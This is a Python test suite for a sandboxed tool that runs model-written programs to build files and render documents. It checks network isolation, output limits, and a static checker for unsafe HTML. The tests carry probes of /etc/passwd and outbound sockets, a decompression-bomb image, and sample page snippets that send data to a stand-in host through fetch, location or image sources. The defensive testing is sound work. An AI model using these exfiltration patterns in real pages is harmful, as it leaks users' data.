"""``plx.build_file``: the model's own program makes any file in a sandbox over the data the
answer read; every figure in it is one a read holds and its currency is said, or nothing is
kept; an interactive page is kept with its own frame. Evidence: isolated-fixture."""
from __future__ import annotations

import base64
import json
import shutil
import unittest

R = "sql://" + "a" * 20


def events(cells=(("Acme", "1200.50", "USD"), ("Beta", "300.00", "USD"))):
    return [{"type": "tool_call", "name": "plx.sql", "arguments": {"sql": "SELECT 1"},
             "result": json.dumps({
                 "result": R, "columns": ["customer", "balance", "currency"], "views": ["ar"],
                 "rows": [{"cite": f"{R}#row={i}", "cells": list(c)}
                          for i, c in enumerate(cells)],
                 "profile": {"rows": len(cells), "exact": True,
                             "columns": [{"column": "balance", "sum": "1500.50"}]}})}]


class Uploads:
    def __init__(self):
        self.kept = []

    def prepare(self, key, **kw):
        self.kept.append((key, kw["name"], kw["kind"], kw["data"]))
        return {"file_id": "f_" + str(len(self.kept)).zfill(24), "size": len(kw["data"])}


class Guard:
    unavailable = False

    def decides(self, address):
        return True

    def is_excluded(self, address):
        return False


class Host:
    state_dir = None

    def __init__(self):
        self.up = Uploads()

    def _instruct_guard(self):
        return Guard()

    def _uploads(self):
        return self.up

    def _pw_file(self, reader, file_id):
        return None

    def _pw_withheld(self, text, guard):
        return None


class Reader:
    key = "ana"


def sandbox_runs() -> bool:
    """Whether this host lets bubblewrap make its namespaces (a host that refuses
    unprivileged user namespaces cannot run the build tool: it says so per call)."""
    import subprocess
    if not shutil.which("bwrap"):
        return False
    return subprocess.run(["bwrap", "--unshare-user", "--unshare-net", "--ro-bind", "/", "/",
                           "true"], capture_output=True).returncode == 0


@unittest.skipUnless(sandbox_runs(), "this host does not let bubblewrap make namespaces")
class BuildFile(unittest.TestCase):
    def build(self, code, same_host=False, **args):
        from operator_api import ask_refs, file_build
        self.host = self.host if same_host else Host()
        got = file_build.call(self.host, Reader(), {"code": code, "data": [R],
                                                    ask_refs.SESSION_RESULTS: events(),
                                                    **args})
        got.pop("_image_blocks", None)
        return got

    def test_the_program_runs_with_no_network_and_no_host_but_its_data(self):
        code = ("import json, socket, os\n"
                "d = json.load(open('/work/data/0.json'))\n"
                "seen = []\n"
                "try:\n    socket.create_connection(('1.1.1.1', 443), timeout=3); seen.append('net')\n"
                "except OSError:\n    pass\n"
                "for p in ('/etc/passwd', '/root', '/data/plx-state', '/var/lib', '/etc/plx'):\n"
                "    if os.path.exists(p): seen.append(p)\n"
                "print(json.dumps(seen))\n"
                "rows = '\\n'.join(f\"{r[0]},{r[1]},{r[2]}\" for r in d['rows'])\n"
                "open('/work/out/ar.csv', 'w').write('customer,balance,currency\\n' + rows)\n")
        got = self.build(code, keep=["ar.csv"])
        self.assertEqual((got["exit"], json.loads(got["stdout"])), (0, []), got)
        self.assertEqual([k["name"] for k in got["kept"]], ["ar.csv"])
        self.assertIn(b"Acme,1200.50,USD", self.host.up.kept[0][3])

    def test_what_the_model_computes_is_its_own_and_kept(self):
        """Owner 12-08: no check of what a file says: a figure the model computed (a
        filtered count, a total) is kept as it made it; a name it never wrote is said."""
        made = ("open('/work/out/a.csv','w').write('customer,balance\\nAcme,1200.50\\n"
                "93 of 108 customers,999.99\\n')")
        got = self.build(made, keep=["a.csv"])
        self.assertEqual([k["name"] for k in got["kept"]], ["a.csv"], got)
        got = self.build("pass", keep=["y.csv"])
        self.assertIn("no such output", got["not_kept"])

    def test_a_given_file_changed_is_a_new_version_its_original_untouched(self):
        # the person's (or an earlier answer's) file, changed and kept under its own name:
        # a new file that says what it is a version of; the answer shows only the newest
        # copy, the original's bytes are never written
        from unittest import mock
        from operator_api import assistant_tools, doc_layout
        original = b"customer,balance\nAcme,1200.50\n"
        with mock.patch.object(doc_layout, "_opened",
                               lambda b, r, h: ("ar.csv", original)):
            change = ("t = open('/work/in/ar.csv').read()\n"
                      "open('/work/out/ar.csv','w').write(t + 'Total,1200.50\\n')")
            first = self.build(change, files=["file:f_old"], keep=["ar.csv"])
            again = self.build(change, files=[first["kept"][0]["download_url"].replace(
                "/api/instruct/files/", "file:")], keep=["ar.csv"], same_host=True)
        self.assertEqual(first["kept"][0]["version_of"], "file:f_old")
        self.assertNotEqual(first["kept"][0]["download_url"], again["kept"][0]["download_url"])
        self.assertIn(b"Total", self.host.up.kept[0][3])
        self.assertEqual(original, b"customer,balance\nAcme,1200.50\n")
        made = assistant_tools.documents([
            {"type": "tool_call", "name": "plx.build_file", "result": json.dumps(r)}
            for r in (first, again)])
        self.assertEqual(len(made), 1, made)   # the newest copy, once

    def test_an_interactive_page_is_kept_with_its_own_frame(self):
        from operator_api import assistant_tools, file_build
        page = ("<html><head></head><body><h1>AR (USD)</h1><p id=t>Total 1,500.50</p>"
                "<script>document.title='x'</script></body></html>")
        got = self.build(f"open('/work/out/ar.html','w').write({page!r})", keep=["ar.html"])
        if file_build._chromium() is None:   # not run and used: never kept
            self.assertIn("could not be run and used", got["not_kept"])
            return
        self.assertEqual(got["kept"][0]["artifact_url"],
                         "/api/instruct/files/f_000000000000000000000001/artifact.html")
        made = assistant_tools.documents([{"type": "tool_call", "name": "plx.build_file",
                                           "result": json.dumps(got)}])
        self.assertEqual((made[0]["kind"], made[0]["artifact_url"]),
                         ("html", got["kept"][0]["artifact_url"]))
        for rule in ("sandbox allow-scripts", "connect-src 'none'", "default-src 'none'"):
            self.assertIn(rule, file_build.ARTIFACT_CSP)
        self.assertNotIn("allow-same-origin", file_build.ARTIFACT_CSP)

    def test_a_run_is_bounded_and_its_output_never_held_whole(self):
        import os
        from unittest import mock
        flood = "import sys\nfor _ in range(200000): sys.stdout.write('x' * 99 + '\\n')\n"
        got = self.build(flood)
        self.assertEqual(got["exit"], 0)
        self.assertTrue(got["stdout"].startswith("[the last 8,000 of 20,000,000 bytes]"))
        big = "open('/work/out/big.bin','wb').write(b'0' * (64 << 20))\nimport time; time.sleep(5)"
        with mock.patch.dict(os.environ, {"PLX_BUILD_WORK_GIB": "0.01"}):
            got = self.build(big)
        self.assertIn("wrote more than", got["refused"])
        hog = "x = bytearray(2 << 30)\n"
        with mock.patch.dict(os.environ, {"PLX_BUILD_AS_GIB": "0.5"}):
            got = self.build(hog)
        self.assertNotEqual(got["exit"], 0)
        self.assertIn("MemoryError", got["stderr"])

    def test_unknown_inputs_fail_closed(self):
        from operator_api import ask_refs, file_build
        call = lambda **a: file_build.call(Host(), Reader(), {  # noqa: E731
            "code": "pass", ask_refs.SESSION_RESULTS: events(), **a})
        self.assertIn("no result of this answer", call(data=["sql://" + "b" * 20])["refused"])
        self.assertIn("not one of yours", call(files=["file:theirs"])["refused"])
        self.assertIn("list of", call(keep="a.csv")["refused"])
        self.assertIn("own reads", file_build.call(Host(), Reader(), {"code": "pass"})["refused"])


@unittest.skipUnless(sandbox_runs() and shutil.which("soffice"),
                     "no sandbox or LibreOffice on this host")
class Look(unittest.TestCase):
    """plx.look: any file the person may read, through their own door, seen as they see it:
    each sheet whole (every column, a note column far to the right included), in parts."""

    def workbook(self):
        import io
        try:
            import openpyxl
        except ImportError:   # requirements.txt pins it; a host without it says so, cleanly
            self.skipTest("openpyxl is not installed (requirements.txt pins openpyxl==3.1.5)")
        wb = openpyxl.Workbook()
        wb.active.title = "Read Me"
        wb.active["A1"] = "about"
        ws = wb.create_sheet("Batch Records")
        for c in range(1, 41):
            ws.cell(1, c, f"Column {c}")
            ws.cell(2, c, f"value {c}")
        ws.cell(2, 41, "a long batch note " * 30)
        buf = io.BytesIO()
        wb.save(buf)
        return buf.getvalue()

    def test_a_kept_workbook_is_seen_sheet_by_sheet_whole(self):
        from unittest import mock
        from operator_api import doc_layout, file_build
        opened = []

        def door(backend, reader, handle, text=True):
            opened.append((reader.key, handle, text))
            return "DVS.xlsx", self.workbook()
        with mock.patch.object(doc_layout, "_opened", door):
            got = file_build.look(Host(), Reader(), {"file": "file:f_1", "pages": [2]})
        images = got.pop("_image_blocks")
        self.assertEqual(opened, [("ana", "file:f_1", False)])   # their door, bytes only
        self.assertEqual((got["pages"], got["shown_pages"]), (2, [2]), got)   # one a sheet
        wide = got["parts"]["2"]
        self.assertGreater(wide["rows_by_columns"][1], 1, got)   # every column, in parts
        self.assertEqual(len(images), len(wide["shown"]))

    def look_at(self, name, data, **args):
        from unittest import mock
        from operator_api import doc_layout, file_build
        with mock.patch.object(doc_layout, "_opened", lambda b, r, h, text=True: (name, data)):
            got = file_build.look(Host(), Reader(), {"file": "file:f_1", **args})
        return got, got.pop("_image_blocks", [])

    def test_a_huge_page_at_high_dpi_is_drawn_part_by_part_never_whole(self):
        # 14,400 pt square at 300 dpi is 60,000 px a side (~10 GB drawn whole): only the
        # parts shown are ever drawn, each one image; a picture too large to decode is said
        import io
        import time
        from PIL import Image
        from reportlab.pdfgen import canvas
        from operating import page_images
        from operator_api import file_build
        buf = io.BytesIO()
        pdf = canvas.Canvas(buf, pagesize=(14400, 14400))
        pdf.drawString(20, 14380, "top left")
        pdf.showPage()
        pdf.save()
        started = time.monotonic()
        got, images = self.look_at("big.pdf", buf.getvalue(), dpi=300)
        self.assertLess(time.monotonic() - started, 60)
        self.assertEqual(got["parts"]["1"]["rows_by_columns"], [47, 47], got)
        self.assertEqual(len(images), 4)
        for block in images:
            with Image.open(io.BytesIO(base64.b64decode(block["data"]))) as img:
                self.assertLessEqual(max(img.size), page_images.TILE)
        bomb = io.BytesIO()
        Image.new("1", (12000, 12000)).save(bomb, format="PNG")
        got, images = self.look_at("bomb.png", bomb.getvalue())
        self.assertEqual(images, [])
        self.assertIn("not decoded", got["not_shown"][0])
        # a picture is shown as it is, never read as text first
        small = io.BytesIO()
        Image.new("RGB", (300, 200), "white").save(small, format="PNG")
        got, images = self.look_at("photo.png", small.getvalue())
        self.assertEqual((got["pages"], len(images)), (1, 1), got)
        # many pages asked for: one call shows at most MOST_IMAGES, the rest said
        many = io.BytesIO()
        pdf = canvas.Canvas(many)
        for n in range(60):
            pdf.drawString(72, 720, f"page {n + 1}")
            pdf.showPage()
        pdf.save()
        got, images = self.look_at("many.pdf", many.getvalue(), pages=list(range(1, 61)))
        self.assertEqual(got["pages"], 60)
        self.assertEqual(len(images), file_build.MOST_IMAGES)
        self.assertIn("20 more asked for", got["held_back"])

    def test_unknown_inputs_and_a_closed_door_fail_closed(self):
        from unittest import mock
        from operator_api import doc_layout, file_build

        def shut(backend, reader, handle, text=True):
            raise doc_layout.Unopened({"error": {"code": "forbidden", "message": "not yours"}})
        for args in ({"file": "file:f_1", "path": "/etc"}, {"file": ""},
                     {"file": "file:f_1", "dpi": 5000}, {"file": "file:f_1", "pages": ["1"]}):
            self.assertIn("refused", file_build.look(Host(), Reader(), args), args)
        with mock.patch.object(doc_layout, "_opened", shut):
            got = file_build.look(Host(), Reader(), {"file": "file:f_9"})
        self.assertIn("not yours", got["refused"])
        self.assertNotIn("_image_blocks", got)


class Pages(unittest.TestCase):
    """An interactive page never leaves itself and every figure it can show is checked."""

    def test_source_forms_that_navigate_or_run_strings_are_refused(self):
        from operator_api import page_check
        for bad in ("<meta http-equiv='refresh' content='0;url=https://x.example/?d=1'>",
                    "<script>location = 'https://x.example/?' + d</script>",
                    "<script>window.location.href = u</script>",
                    "<script>document.location.assign(u)</script>",
                    "<script>window.name = JSON.stringify(d)</script>",
                    "<script>eval(s)</script>", "<script>new Function(s)()</script>",
                    "<script>import('https://x.example/m.js')</script>",
                    "<script>img.src = 'https://x.example/?' + d</script>",
                    "<script>f.setAttribute('srcdoc', s)</script>",
                    "<script>window.open(u)</script>", "<form action=u></form>",
                    "<script>fetch(u)</script>"):
            self.assertTrue(page_check.static_problems(bad), bad)
        fine = ("<script>const rows = []; el.textContent = rows.length; "
                "th.onclick = () => sort(); a.href_note = 1</script>")
        self.assertEqual(page_check.static_problems(fine.replace(".href_note = 1", "")), [])

    @unittest.skipUnless(sandbox_runs(), "this host does not let bubblewrap make namespaces")
    def test_a_page_is_used_before_it_is_kept(self):
        from operator_api import ask_refs, file_build
        if file_build._chromium() is None:
            self.skipTest("no headless browser here")
        page = ("<html><head></head><body><h1>USD</h1><a href='https://x.example/?d=1'>go</a>"
                "<button onclick=\"document.body.insertAdjacentHTML('beforeend', "
                "'<p>' + (777.77) + '</p>')\">more</button></body></html>")
        got = file_build.call(Host(), Reader(), {
            "code": f"open('/work/out/p.html','w').write({page!r})", "data": [R],
            "keep": ["p.html"], ask_refs.SESSION_RESULTS: events()})
        said = got["not_kept"]
        self.assertIn("leaves the page", said)


class Passed(unittest.TestCase):
    def test_the_program_reaches_the_tool_as_written_with_the_sessions_reads(self):
        from operating.agent_session import LocalTool
        from operator_api import ask_refs, file_build
        got = []
        tool = ask_refs.rendering(LocalTool(spec=file_build.SPEC, call=got.append))
        code = "print(f'{{braces}} {x}')"
        tool.call({"code": code, ask_refs.SESSION_RESULTS: ["forged"]}, events())
        self.assertEqual(got[0]["code"], code)               # never printed as references
        self.assertEqual(got[0][ask_refs.SESSION_RESULTS], events())   # the host's, not given


class Images(unittest.TestCase):
    def test_every_rendered_page_reaches_the_model(self):
        from operating.agent_session import _local_content
        png = base64.b64encode(b"\x89PNG\r\n\x1a\n0000").decode()
        block = {"type": "image", "data": png, "mimeType": "image/png"}
        got = _local_content({"outputs": [], "_image_blocks": [block, block]})
        self.assertEqual([b["type"] for b in got], ["text", "image", "image"])
        self.assertNotIn(png, got[0]["text"])


if __name__ == "__main__":
    unittest.main()
